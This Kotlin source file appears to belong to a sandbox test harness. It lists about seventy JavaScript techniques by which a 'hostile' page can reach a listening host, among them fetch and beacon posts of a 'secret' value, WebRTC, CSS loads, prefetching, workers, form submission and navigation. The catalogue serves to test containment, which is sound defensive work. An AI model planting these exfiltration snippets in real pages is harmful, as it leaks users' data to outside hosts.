package io.github.sodafmr.cardo.creations.box

/**
 * Ways for a page to reach the network. Each one gets an address with a port of its own, so whoever listens there knows
 * which one came through. `U` is that address, `W` a window that still has every constructor, if the page can get one.
 */
internal class Attack(val name: String, val script: String, val leaves: Boolean = false)

internal object Attacks {
    private fun stay(name: String, script: String) = Attack(name, script)

    /** One that takes the page away, so it gets a page for itself. */
    private fun leave(name: String, script: String) = Attack(name, script, leaves = true)

    private fun tag(name: String, element: String, vararg attributes: String) =
        stay(name, "const e = document.createElement('$element'); " + attributes.joinToString("; ") { "e.setAttribute('${it.substringBefore('=')}', ${it.substringAfter('=')})" } + "; document.body.append(e);")

    val all: List<Attack> = listOf(
        stay("fetch", "W.fetch(U)"),
        stay("fetch without cors", "W.fetch(U, { mode: 'no-cors', keepalive: true, method: 'POST', body: 'secret' })"),
        stay("fetchLater", "W.fetchLater(U, { activateAfter: 0 })"),
        stay("XMLHttpRequest", "const x = new W.XMLHttpRequest(); x.open('GET', U); x.send()"),
        stay("sendBeacon", "W.navigator.sendBeacon(U, 'secret')"),
        stay("WebSocket", "new W.WebSocket(U.replace('https', 'wss'))"),
        stay("EventSource", "new W.EventSource(U)"),
        stay("WebTransport", "new W.WebTransport(U)"),
        stay("WebRTC over tcp", "const p = new W.RTCPeerConnection({ iceServers: [{ urls: 'turn:' + H + ':' + P + '?transport=tcp', username: 'a', credential: 'b' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o))"),
        stay("WebRTC over tls", "const p = new W.RTCPeerConnection({ iceServers: [{ urls: 'turns:' + H + ':' + P, username: 'a', credential: 'b' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o))"),
        stay("WebRTC over udp", "const p = new W.RTCPeerConnection({ iceServers: [{ urls: 'stun:' + H + ':' + P }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o))"),
        tag("img", "img", "src=U"),
        tag("img srcset", "img", "srcset=U + ' 2x'"),
        tag("img attributionsrc", "img", "attributionsrc=U", "src='data:,'"),
        tag("input image", "input", "type='image'", "src=U"),
        tag("video", "video", "src=U", "autoplay=''", "muted=''"),
        tag("audio", "audio", "src=U", "autoplay=''"),
        tag("video poster", "video", "poster=U"),
        stay("text track", "document.body.insertAdjacentHTML('beforeend', '<video src=\"data:video/mp4;base64,AAAA\"><track default src=\"' + U + '\"></video>')"),
        stay("background", "document.body.style.backgroundImage = 'url(' + U + ')'"),
        stay("cursor", "document.body.insertAdjacentHTML('beforeend', '<style>html{cursor:url(' + U + '),auto}</style>')"),
        stay("content", "document.body.insertAdjacentHTML('beforeend', '<style>body::after{content:url(' + U + ')}</style>')"),
        stay("mask", "document.body.insertAdjacentHTML('beforeend', '<p style=\"width:9px;height:9px;background:red;mask-image:url(' + U + ')\">x</p>')"),
        stay("@import", "document.body.insertAdjacentHTML('beforeend', '<style>@import url(' + U + ');</style>')"),
        stay("@font-face", "document.body.insertAdjacentHTML('beforeend', '<style>@font-face{font-family:q;src:url(' + U + ')}</style><p style=\"font-family:q\">x</p>')"),
        stay("FontFace", "new W.FontFace('r', 'url(' + U + ')').load()"),
        tag("stylesheet", "link", "rel='stylesheet'", "href=U"),
        tag("icon", "link", "rel='icon'", "href=U"),
        tag("manifest", "link", "rel='manifest'", "href=U"),
        tag("preload", "link", "rel='preload'", "as='image'", "href=U"),
        tag("modulepreload", "link", "rel='modulepreload'", "href=U"),
        tag("prefetch", "link", "rel='prefetch'", "href=U"),
        tag("prerender", "link", "rel='prerender'", "href=U"),
        tag("preconnect", "link", "rel='preconnect'", "href=U"),
        tag("dns-prefetch", "link", "rel='dns-prefetch'", "href=U"),
        stay("speculation rules, prefetch", "const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: [U], eagerness: 'immediate' }] }); document.body.append(s)"),
        stay("speculation rules, prerender", "const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prerender: [{ source: 'list', urls: [U], eagerness: 'immediate' }] }); document.body.append(s)"),
        tag("script", "script", "src=U"),
        tag("module", "script", "type='module'", "src=U"),
        stay("import()", "import(U)"),
        tag("iframe", "iframe", "src=U"),
        stay("iframe srcdoc", "const f = document.createElement('iframe'); f.srcdoc = '<img src=\"' + U + '\">'; document.body.append(f)"),
        stay("iframe of data", "const f = document.createElement('iframe'); f.src = 'data:text/html,<img src=\"' + U + '\">'; document.body.append(f)"),
        stay("iframe of blob", "const f = document.createElement('iframe'); f.src = URL.createObjectURL(new Blob(['<img src=\"' + U + '\">'], { type: 'text/html' })); document.body.append(f)"),
        tag("object", "object", "data=U"),
        tag("embed", "embed", "src=U"),
        stay("svg image", "document.body.insertAdjacentHTML('beforeend', '<svg><image href=\"' + U + '\" width=\"9\" height=\"9\"/></svg>')"),
        stay("svg use", "document.body.insertAdjacentHTML('beforeend', '<svg><use href=\"' + U + '#a\"/></svg>')"),
        stay("worker", "new W.Worker(URL.createObjectURL(new Blob(['fetch(\"' + U + '\")'])))"),
        stay("worker of data", "new W.Worker('data:text/javascript,' + encodeURIComponent('fetch(\"' + U + '\")'))"),
        stay("shared worker", "new W.SharedWorker(URL.createObjectURL(new Blob(['fetch(\"' + U + '\")'])))"),
        stay("service worker", "W.navigator.serviceWorker.register(U)"),
        stay("worklet", "new W.AudioContext().audioWorklet.addModule(U)"),
        stay("paint worklet", "W.CSS.paintWorklet.addModule(U)"),
        stay("form into a frame", "document.body.insertAdjacentHTML('beforeend', '<iframe name=t></iframe><form target=t method=post action=\"' + U + '\"><input name=a value=secret></form>'); document.forms[document.forms.length - 1].submit()"),
        stay("payment", "new W.PaymentRequest([{ supportedMethods: U }], { total: { label: 'a', amount: { currency: 'EUR', value: '1' } } }).canMakePayment()"),
        stay("copy protection", "W.navigator.requestMediaKeySystemAccess('com.widevine.alpha', [{ initDataTypes: ['cenc'], videoCapabilities: [{ contentType: 'video/mp4;codecs=\"avc1.42E01E\"' }] }]).then((a) => a.createMediaKeys())"),
        leave("window.open", "W.open(U)"),
        leave("link in a new window", "const a = document.createElement('a'); a.href = U; a.target = '_blank'; document.body.append(a); a.click()"),
        leave("link with ping", "const a = document.createElement('a'); a.href = '#x'; a.ping = U; document.body.append(a); a.click()"),
        leave("download", "const a = document.createElement('a'); a.href = U; a.download = 'x'; document.body.append(a); a.click()"),
        leave("location", "location.href = U"),
        leave("location.replace", "location.replace(U)"),
        leave("form", "const f = document.createElement('form'); f.method = 'post'; f.action = U; document.body.append(f); f.submit()"),
        leave("meta refresh", "document.head.insertAdjacentHTML('beforeend', '<meta http-equiv=refresh content=\"0;url=' + U + '\">')"),
        leave("page written by itself", "document.open(); document.write('<script src=\"' + U + '\"></' + 'script><img src=\"' + U + '\">'); document.close()"),
        leave("page of blob", "location.href = URL.createObjectURL(new Blob(['<img src=\"' + U + '\"><script>fetch(\"' + U + '\")</' + 'script>'], { type: 'text/html' }))"),
        leave("page of data", "location.href = 'data:text/html,<img src=\"' + U + '\">'"),
        leave("page of javascript", "location.href = 'javascript:\"<img src=' + U + '>\"'"),
    )

    /** A page that runs [attacks], each on its own and whatever happens to the others. */
    fun page(attacks: List<Attack>, host: (Attack) -> String, port: (Attack) -> Int): String = buildString {
        append("<p id=x>hostile</p>\n<script>\n'use strict';\n")
        append("const W = (() => { try { const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.fetch.name; return f.contentWindow; } catch { return window; } })();\n")
        append("addEventListener('unhandledrejection', (e) => e.preventDefault());\naddEventListener('load', () => {\n")
        for (attack in attacks) {
            append("try { (() => { const H = '").append(host(attack)).append("', P = ").append(port(attack)).append(", U = 'https://' + H + ':' + P + '/' + P; ")
            append(attack.script).append(" })(); } catch {}\n")
        }
        append("});\n</script>")
    }
}
